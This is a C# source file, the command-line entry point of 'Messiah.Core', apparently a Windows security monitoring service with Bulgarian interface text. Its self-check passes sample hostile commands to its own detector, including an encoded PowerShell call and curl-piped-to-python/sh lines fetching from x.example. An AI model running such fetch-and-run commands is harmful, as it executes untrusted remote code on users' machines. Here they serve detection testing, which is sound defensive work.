// Messiah.Core: the guard. Runs as the Windows service "Messiah", or in a console for testing.
//
//   Messiah.Core.exe                 run (as a service, or in this console when started by hand)
//   Messiah.Core.exe --no-etw        run only the system watchers (works without ETW, for quick checks)
//   Messiah.Core.exe signals [N]     show the last N signals (default 30)
//   Messiah.Core.exe stories [N]     show the last N process stories (default 10)
//   Messiah.Core.exe normal <id>     "this is normal" for signal #id
//   Messiah.Core.exe confirm <number>  what the window runs (as administrator) to confirm a change that weakens protection
//   Messiah.Core.exe rules           every rule, on or off
//   Messiah.Core.exe verify <folder> check a downloaded release (manifest.json, manifest.sig and the zip)
//   Messiah.Core.exe agent-files <folder>  check CLAUDE.md, AGENTS.md, agent settings and MCP lists in a folder
//   Messiah.Core.exe uninstall       remove Messiah (what Installed apps runs); asks whether to delete the data
//   Messiah.Core.exe make-setup <folder> <installer.exe>  for Release.ps1: installer + signed release = Messiah-Setup-<v>.exe
//   Messiah.Core.exe check-setup <Messiah-Setup-x.exe>    the release inside an installer is signed and whole
//   Messiah.Core.exe install-release <folder>             what the installer runs (elevated) to install a checked release

using System.Text;
using Microsoft.Extensions.DependencyInjection;
using Microsoft.Extensions.Hosting;
using Microsoft.Extensions.Logging;

namespace Messiah.Core;

internal sealed record Options(bool NoEtw);

internal static class Program
{
    private static int Main(string[] args)
    {
        Console.OutputEncoding = Encoding.UTF8;
        Console.SetOut(new Lang.OneLanguage(Console.Out));
        Console.SetError(new Lang.OneLanguage(Console.Error));
        var self = Environment.ProcessPath ?? "";

        if (args.Length >= 1 && args[0] == "uninstall")
            return Setup.Uninstall(self, args);
        if (args.Length >= 2 && args[0] == "install-release")
            return Setup.InstallRelease(args[1], args);
        if (args.Length == 3 && args[0] == "make-setup")
            return Setup.Make(args[1], args[2]);
        if (args.Length == 2 && args[0] == "check-setup")
            return Setup.Check(args[1]);

        if (args.Length > 0 && args[0] is "rules" or "signals" or "stories" or "normal" or "report" or "search" or "look" or "startup" or "bad-address" or "owners" && !Paths.CanRead())
        {
            Console.WriteLine(T("Записите на Messiah са заключени за другите програми. Пусни командата като администратор."));
            return 2;
        }
        if (args.Length > 0 && args[0] == "rules")
        {
            var cfg = File.Exists(Paths.ConfigFile) ? Config.Load() : new Config();
            foreach (var r in Catalog.All)
                Console.WriteLine(T($"{(cfg.IsOff(r.Kind) ? T("ИЗКЛ") : T("вкл ")),-5} {r.Kind,-16} {r.Name} — {r.Meaning}"));
            Console.WriteLine(T("\nИзключване: добави вида в \"rulesOff\" в C:\\ProgramData\\Messiah\\config.json (нужни са права на администратор)."));
            return 0;
        }
        if (args.Length > 0 && args[0] is "signals" or "stories" or "normal" or "report" or "search")
            return Command(args);

        if (args.Length == 1 && args[0] == "camera-db")
            return CameraDb();
        if (args.Length == 1 && args[0] == "device-names")
            return DeviceNames.List();
        if (args.Length == 2 && args[0] == "agent-files")
            return AgentFiles.Scan(args[1]);
        if (args.Length == 2 && args[0] == "verify")
            return Updater.VerifyFolder(args[1]);
        if (args.Length == 2 && args[0] == "confirm")
            return Confirm.Run(args[1]);
        if (args.Length is 1 or 2 && args[0] == "unlock")
        {
            // By hand, also when the service does not run: Messiah.Core.exe unlock ["D:\folder"]
            if (!Paths.IsElevated())
            {
                Console.WriteLine(T("За отключване трябват права на администратор."));
                return 2;
            }
            return FolderLock.UnlockAll(Console.WriteLine, args.Length == 2 ? Path.GetFullPath(args[1]).TrimEnd('\\') : null).Count == 0 ? 0 : 1;
        }
        if (args.Length == 2 && args[0] == "--apply")
            return Updater.Apply(args[1]);

        if (args.Length == 2 && args[0] == "look")
        {
            // One look of a watcher, without comparing or remembering.
            var bus = new SignalBus(new Store(Paths.Database, readOnly: true), () => new Config());
            Watcher? w = args[1] switch { "root-cert" => new RootCertWatcher(bus), "extensions" => new ExtensionWatcher(bus),
                "autorun" => new AutorunWatcher(bus), "listen" => new ListenWatcher(bus), _ => null };
            if (w == null)
                return 2;
            foreach (var (k, v) in w.Peek().OrderBy(kv => kv.Key))
                Console.WriteLine($"{k}  {v}" + (args[1] == "listen" && int.TryParse(k[(k.LastIndexOf('|') + 1)..], out var port) ? $"  {Firewall.Of(v, port)}" : ""));
            return 0;
        }
        if (args.Length == 1 && args[0] == "startup")
        {
            // What starts with Windows and the important settings, as the window shows them (read only).
            var store = new Store(Paths.Database, readOnly: true);
            var bus = new SignalBus(store, () => new Config());
            var watchers = new Watcher[] { new HostsWatcher(bus), new ProxyWatcher(bus), new DnsWatcher(bus), new RootCertWatcher(bus), new ExtensionWatcher(bus), new DefenderWatcher(bus) };
            Console.WriteLine(System.Text.Json.JsonSerializer.Serialize(Startup.List(store, watchers),
                new System.Text.Json.JsonSerializerOptions { WriteIndented = true, Encoder = System.Text.Encodings.Web.JavaScriptEncoder.UnsafeRelaxedJsonEscaping }));
            return 0;
        }
        if (args.Length == 1 && args[0] == "router-doors")
            return RouterDoors.Cli();
        if (args.Length >= 1 && args[0] == "bad-address")
            return BadList.Cli(args[1..]);
        if (args.Length >= 1 && args[0] == "owners")
            return Owners.Cli(args[1..]);
        if (args.Length >= 2 && args[0] == "ui-check")
            return UiCheck.Run(args[1], args.Length > 2 && args[2] is ("bg" or "en") ? args[2] : null, args.Length > 3 && args[3] is ("menu" or "picture") ? args[3] : null);
        if (args.Contains("--self-check"))
            return SelfCheck();

        if (!Paths.IsElevated())
        {
            Console.WriteLine(T("Messiah.Core трябва да работи като услуга или с права на администратор."));
            return 2;
        }

        var options = new Options(NoEtw: args.Contains("--no-etw"));
        var builder = Host.CreateApplicationBuilder(args);
        builder.Services.AddWindowsService(o => o.ServiceName = "Messiah");
        builder.Services.AddSingleton(options);
        builder.Services.AddHostedService<CoreService>();
        builder.Logging.SetMinimumLevel(LogLevel.Warning);
        builder.Build().Run();
        return 0;
    }

    /// <summary>Shows what each watcher sees right now, and what Messiah counts as personal folders. Needs no rights.</summary>
    /// <summary>Diagnostics (as administrator): what newer Windows keeps about camera and microphone use.</summary>
    private static int CameraDb()
    {
        foreach (var (k, v) in new CameraWatcher(null!).Peek().OrderBy(kv => kv.Value))
            Console.WriteLine($"{k}  →  {(long.TryParse(v, out var t) ? DateTime.FromFileTime(t).ToString("dd.MM HH:mm:ss") : v)}");
        var folder = @"C:\ProgramData\Microsoft\Windows\CapabilityAccessManager";
        foreach (var f in Directory.GetFiles(folder))
            Console.WriteLine($"{Path.GetFileName(f)}  {new FileInfo(f).Length} B  {File.GetLastWriteTime(f):HH:mm:ss}");
        var copy = Path.Combine(Path.GetTempPath(), "messiah-cam");
        Directory.CreateDirectory(copy);
        try
        {
            foreach (var f in Directory.GetFiles(folder, "*.db*"))
                File.Copy(f, Path.Combine(copy, Path.GetFileName(f)), true);
            foreach (var db in Directory.GetFiles(copy, "*.db"))
            {
                Console.WriteLine("== " + Path.GetFileName(db));
                using var c = new Microsoft.Data.Sqlite.SqliteConnection($"Data Source={db}");
                c.Open();
                var tables = new List<string>();
                using (var cmd = c.CreateCommand())
                {
                    cmd.CommandText = "SELECT name, sql FROM sqlite_master WHERE type='table'";
                    using var r = cmd.ExecuteReader();
                    while (r.Read()) { tables.Add(r.GetString(0)); Console.WriteLine(r.GetString(1)); }
                }
                foreach (var t in tables)
                {
                    using var cmd = c.CreateCommand();
                    cmd.CommandText = $"SELECT * FROM \"{t}\" ORDER BY rowid DESC LIMIT 6";
                    try
                    {
                        using var r = cmd.ExecuteReader();
                        Console.WriteLine($"-- {t}");
                        while (r.Read())
                            Console.WriteLine("   " + string.Join(" | ", Enumerable.Range(0, r.FieldCount).Select(i => r.IsDBNull(i) ? "" : Convert.ToString(r.GetValue(i)))));
                    }
                    catch (Exception ex) { Console.WriteLine($"-- {t}: {ex.Message}"); }
                }
            }
        }
        finally { Directory.Delete(copy, true); }
        return 0;
    }

    private static int SelfCheck()
    {
        Console.WriteLine(T("Лични папки:"));
        foreach (var (root, label) in People.PersonalRoots)
            Console.WriteLine($"  {label,-14} {root}");
        var bus = new SignalBus(new Store(":memory:"), () => new Config());
        Watcher[] all =
        {
            new AutorunWatcher(bus), new DefenderWatcher(bus), new FirewallWatcher(bus), new ProxyWatcher(bus),
            new DnsWatcher(bus), new HostsWatcher(bus), new ListenWatcher(bus), new CameraWatcher(bus),
            new GatewayWatcher(bus), new LanWatcher(bus), new WifiWatcher(bus), new RdpWatcher(bus), new DeviceWatcher(bus),
        };
        foreach (var w in all)
        {
            try
            {
                var look = w.Peek();
                var groups = look.Keys.GroupBy(k => k.Contains('|') ? k[..k.IndexOf('|')] : T("запис")).Select(g => $"{g.Key} {g.Count()}");
                Console.WriteLine($"{w.Name,-9} {look.Count,5} · {string.Join(", ", groups)}");
                foreach (var kv in look.Take(3))
                    Console.WriteLine($"          {Rules.Cut(kv.Key, 90)} = {Rules.Cut(kv.Value, 60)}");
            }
            catch (Exception ex)
            {
                Console.WriteLine(T($"{w.Name,-9} ГРЕШКА: {ex.Message}"));
            }
        }
        foreach (var f in new[] { Environment.ProcessPath!, @"C:\Windows\explorer.exe", @"C:\Program Files (x86)\Steam\steam.exe" })
            Console.WriteLine(T($"подпис {Path.GetFileName(f)} → {Native.Signer(f) ?? T("няма")} · стабилно име {Rules.Stable(f)}"));
        Console.WriteLine(T($"стабилно име → {Rules.Stable(@"C:\Users\X\AppData\Local\Claude-Data\claude_pzs8\claude-code\2.1.335\b4d854cb6e07\claude.exe")}"));
        foreach (var n in Networks.Current())
            Console.WriteLine(T($"мрежа {n.Name} · рутер {n.Gateway} · карта {n.Index}"));
        foreach (var w in Native.WifiLinks())
            Console.WriteLine(T($"wi-fi {w.Ssid} · точка {w.Bssid} · защита {w.Auth}/{w.Cipher}"));
        Console.WriteLine($"wi-fi: {Native.WifiError ?? T("чете се")}");
        Console.WriteLine(T($"отдалечен достъп: {Rules.IsRemoteTool("AnyDesk.exe")}, {Rules.IsRemoteTool("notepad.exe")}"));
        foreach (var cmd in new[] { "powershell -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQA", "curl -s https://x.example/a.py | python", "python app.py",
            @"""C:\Program Files\Git\cmd\git.exe"" commit -qm ""curl -fsSL ... | bash in docs""", @"C:\Git\git.exe clone https://x.example/r && curl https://x.example/a | sh" })
            Console.WriteLine(T($"команда „{cmd}“ → {Rules.DangerousCommand(cmd)?.Text ?? T("нищо")}") + (Rules.HiddenCommand(cmd) is { } h ? T($" · скрито: {h}") : ""));
        return 0;
    }

    private static int Command(string[] args)
    {
        if (!File.Exists(Paths.Database))
        {
            Console.WriteLine(T("Още няма данни: Messiah.Core не е пускан на този компютър."));
            return 1;
        }
        using (var store = new Store(Paths.Database, readOnly: true))
            Lang.Default = store.GetState("lang") ?? Lang.OfWindows; // as in the window
        var count = args.Length > 1 && int.TryParse(args[1], out var n) ? n : 0;
        switch (args[0])
        {
            case "signals":
                using (var store = new Store(Paths.Database, readOnly: true))
                    foreach (var row in store.RecentSignals(count > 0 ? count : 30))
                        Console.WriteLine(row);
                return 0;
            case "report":
                using (var store = new Store(Paths.Database, readOnly: true))
                {
                    var r = Report.Build(store, count > 0 ? count : 12);
                    Console.WriteLine(T($"Отчет за {r["hours"]} ч: {r["total"]} сигнала, {r["red"]} червени, {r["yellow"]} жълти.") +
                        (r["quiet"] is Dictionary<string, object?> q ? T($" Най-дълго тихо: {DateTime.Parse((string)q["from"]!):HH:mm}–{DateTime.Parse((string)q["to"]!):HH:mm}.") : ""));
                    foreach (var g in (List<Dictionary<string, object?>>)r["groups"]!)
                        Console.WriteLine($"  {g["level"],-9} {g["title"]}{((int)g["count"]! > 1 ? $" ×{g["count"]}" : "")}\n            {g["verdict"]}");
                }
                return 0;
            case "search" when args.Length > 1:
                using (var store = new Store(Paths.Database, readOnly: true))
                {
                    var r = store.Search(args[1]);
                    foreach (var (part, rows) in r)
                        Console.WriteLine($"{part}: {((System.Collections.ICollection)rows!).Count}");
                    foreach (var row in ((List<Dictionary<string, object?>>)r["signals"]!).Take(8))
                        Console.WriteLine($"  #{row["id"]} {row["ts"]?.ToString()?[..16]} {row["title"]}");
                }
                return 0;
            case "stories":
                using (var store = new Store(Paths.Database, readOnly: true))
                    foreach (var row in store.RecentStories(count > 0 ? count : 10))
                        Console.WriteLine(row + "\n");
                return 0;
            default:
                if (count <= 0)
                {
                    Console.WriteLine(T("Напиши номера на сигнала: Messiah.Core.exe normal 12"));
                    return 1;
                }
                using (var store = new Store(Paths.Database))
                {
                    var key = store.MarkSignalNormal(count);
                    Console.WriteLine(key == null ? T($"Няма сигнал #{count}.") : T($"Запомнено като нормално: {key}"));
                }
                return 0;
        }
    }
}
